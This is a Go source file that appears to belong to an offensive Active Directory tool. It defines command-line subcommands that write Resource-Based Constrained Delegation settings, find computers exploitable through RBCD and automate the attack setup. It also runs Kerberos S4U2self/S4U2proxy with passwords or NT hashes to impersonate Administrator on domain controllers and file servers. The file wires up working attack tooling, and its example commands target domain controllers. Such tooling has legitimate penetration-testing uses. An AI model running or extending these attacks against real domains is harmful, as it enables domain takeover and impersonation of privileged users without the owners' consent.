package main

import (
	"os"

	"github.com/spf13/cobra"
	"github.com/stingrai-io/stingad/internal/auth"
	"github.com/stingrai-io/stingad/internal/output"
	"github.com/stingrai-io/stingad/pkg/kerberos"
	"github.com/stingrai-io/stingad/pkg/ldap"
)

var rbcdSetCmd = &cobra.Command{
	Use:   "rbcd-set",
	Short: "Configure Resource-Based Constrained Delegation",
	Long: `Set RBCD to allow a controlled account to delegate to a target computer.
Writes msDS-AllowedToActOnBehalfOfOtherIdentity.`,
	Example: `  stingad rbcd-set --target DC01$ --controlled MYPC$`,
	Run: func(cmd *cobra.Command, args []string) {
		target, _ := cmd.Flags().GetString("target")
		controlled, _ := cmd.Flags().GetString("controlled")
		if target == "" || controlled == "" {
			output.PrintError("Target and controlled account are required")
			os.Exit(1)
		}
		if err := ldap.SetRBCD(target, controlled); err != nil {
			output.PrintError("Failed to set RBCD: %v", err)
			os.Exit(1)
		}
	},
}

var rbcdGetCmd = &cobra.Command{
	Use:     "rbcd-get",
	Short:   "Get RBCD configuration for a computer",
	Example: `  stingad rbcd-get --target DC01$`,
	Run: func(cmd *cobra.Command, args []string) {
		target, _ := cmd.Flags().GetString("target")
		if target == "" {
			output.PrintError("Target is required")
			os.Exit(1)
		}
		if err := ldap.GetRBCD(target); err != nil {
			output.PrintError("Failed to get RBCD: %v", err)
			os.Exit(1)
		}
	},
}

var rbcdClearCmd = &cobra.Command{
	Use:     "rbcd-clear",
	Short:   "Clear RBCD configuration from a computer",
	Example: `  stingad rbcd-clear --target DC01$ --force`,
	Run: func(cmd *cobra.Command, args []string) {
		target, _ := cmd.Flags().GetString("target")
		force, _ := cmd.Flags().GetBool("force")
		if target == "" {
			output.PrintError("Target is required")
			os.Exit(1)
		}
		if err := ldap.ClearRBCD(target, force); err != nil {
			output.PrintError("Failed to clear RBCD: %v", err)
			os.Exit(1)
		}
	},
}

var findRBCDTargetsCmd = &cobra.Command{
	Use:   "find-rbcd-targets",
	Short: "Find computers exploitable via RBCD attacks",
	Long: `Automatically discover computers where you have permissions to configure RBCD.
Identifies high-value targets like Domain Controllers and checks machine account quota.`,
	Example: `  stingad find-rbcd-targets`,
	Run: func(cmd *cobra.Command, args []string) {
		if err := ldap.FindRBCDTargets(); err != nil {
			output.PrintError("Failed to find RBCD targets: %v", err)
			os.Exit(1)
		}
	},
}

var autoRBCDCmd = &cobra.Command{
	Use:   "auto-rbcd",
	Short: "Automate RBCD attack setup",
	Long: `Automatically configure RBCD attack and provide exploitation commands.
Can create a machine account automatically or use an existing one.`,
	Example: `  stingad auto-rbcd --target DC01$ --create-machine
  stingad auto-rbcd --target DC01$ --controlled ATTACKER$
  stingad auto-rbcd --target DC01$ --create-machine --machine-password MyP@ssw0rd`,
	Run: func(cmd *cobra.Command, args []string) {
		target, _ := cmd.Flags().GetString("target")
		controlled, _ := cmd.Flags().GetString("controlled")
		createMachine, _ := cmd.Flags().GetBool("create-machine")
		password, _ := cmd.Flags().GetString("machine-password")
		if target == "" {
			output.PrintError("Target is required")
			os.Exit(1)
		}
		if err := ldap.AutoRBCD(target, controlled, createMachine, password); err != nil {
			output.PrintError("Failed to setup RBCD: %v", err)
			os.Exit(1)
		}
	},
}

var rbcdS4UCmd = &cobra.Command{
	Use:   "rbcd-s4u",
	Short: "Exploit RBCD: S4U2self+S4U2proxy to impersonate a user on the target",
	Long: `Perform the Kerberos half of an RBCD attack. Using the controlled account's
credentials (password or NT hash via overpass-the-hash), runs S4U2self then
S4U2proxy to obtain a service ticket for the target SPN as an impersonated user
(e.g. Administrator), and writes it to a krb5 credential cache for -k tooling.

The controlled account must already be in the target's
msDS-AllowedToActOnBehalfOfOtherIdentity (see rbcd-set / auto-rbcd).
Controlled-account creds default to the global --user/--password/--hash.`,
	Example: `  stingad rbcd-s4u --controlled ATTACKER$ --controlled-hash <NT> \
      --impersonate Administrator --spn cifs/dc01.corp.local
  stingad -u ATTACKER$ -p 'MachinePass1' rbcd-s4u \
      --impersonate Administrator --spn cifs/file01.corp.local`,
	Run: func(cmd *cobra.Command, args []string) {
		impersonate, _ := cmd.Flags().GetString("impersonate")
		spn, _ := cmd.Flags().GetString("spn")
		controlled, _ := cmd.Flags().GetString("controlled")
		password, _ := cmd.Flags().GetString("controlled-password")
		hash, _ := cmd.Flags().GetString("controlled-hash")
		outFile, _ := cmd.Flags().GetString("out")

		if impersonate == "" || spn == "" {
			output.PrintError("--impersonate and --spn are required")
			os.Exit(1)
		}
		// Default the controlled-account credentials to the global auth context.
		if ctx := auth.GetContext(); ctx != nil {
			if controlled == "" {
				controlled = ctx.Username
			}
			if password == "" {
				password = ctx.Password
			}
			if hash == "" {
				hash = ctx.Hash
			}
		}
		if controlled == "" {
			output.PrintError("Controlled account required (--controlled or global --user)")
			os.Exit(1)
		}
		if password == "" && hash == "" {
			output.PrintError("Controlled account needs --controlled-password or --controlled-hash (or global --password/--hash)")
			os.Exit(1)
		}
		if err := kerberos.S4UExploit(controlled, password, hash, impersonate, spn, outFile); err != nil {
			output.PrintError("RBCD S4U failed: %v", err)
			os.Exit(1)
		}
	},
}

func init() {
	rbcdSetCmd.Flags().String("target", "", "Target computer")
	rbcdSetCmd.Flags().String("controlled", "", "Controlled account")

	rbcdGetCmd.Flags().String("target", "", "Target computer")

	rbcdClearCmd.Flags().String("target", "", "Target computer")
	rbcdClearCmd.Flags().Bool("force", false, "Skip confirmation")

	autoRBCDCmd.Flags().String("target", "", "Target computer")
	autoRBCDCmd.Flags().String("controlled", "", "Controlled account (optional if --create-machine is used)")
	autoRBCDCmd.Flags().Bool("create-machine", false, "Automatically create machine account")
	// Named --machine-password (not --password) so it does not shadow the global
	// --password/-p auth flag, which would break -p for this command.
	autoRBCDCmd.Flags().String("machine-password", "", "Machine account password (auto-generated if not specified)")

	rbcdS4UCmd.Flags().String("impersonate", "", "User to impersonate (e.g. Administrator)")
	rbcdS4UCmd.Flags().String("spn", "", "Target service principal name (e.g. cifs/dc01.corp.local)")
	rbcdS4UCmd.Flags().String("controlled", "", "Controlled account (defaults to global --user)")
	rbcdS4UCmd.Flags().String("controlled-password", "", "Controlled account password (defaults to global --password)")
	rbcdS4UCmd.Flags().String("controlled-hash", "", "Controlled account NT hash for overpass-the-hash (defaults to global --hash)")
	rbcdS4UCmd.Flags().String("out", "", "Output ccache file (default <impersonate>.ccache)")

	rootCmd.AddCommand(assignGroup(groupPrivesc,
		rbcdSetCmd,
		rbcdGetCmd,
		rbcdClearCmd,
		findRBCDTargetsCmd,
		autoRBCDCmd,
		rbcdS4UCmd,
	)...)
}
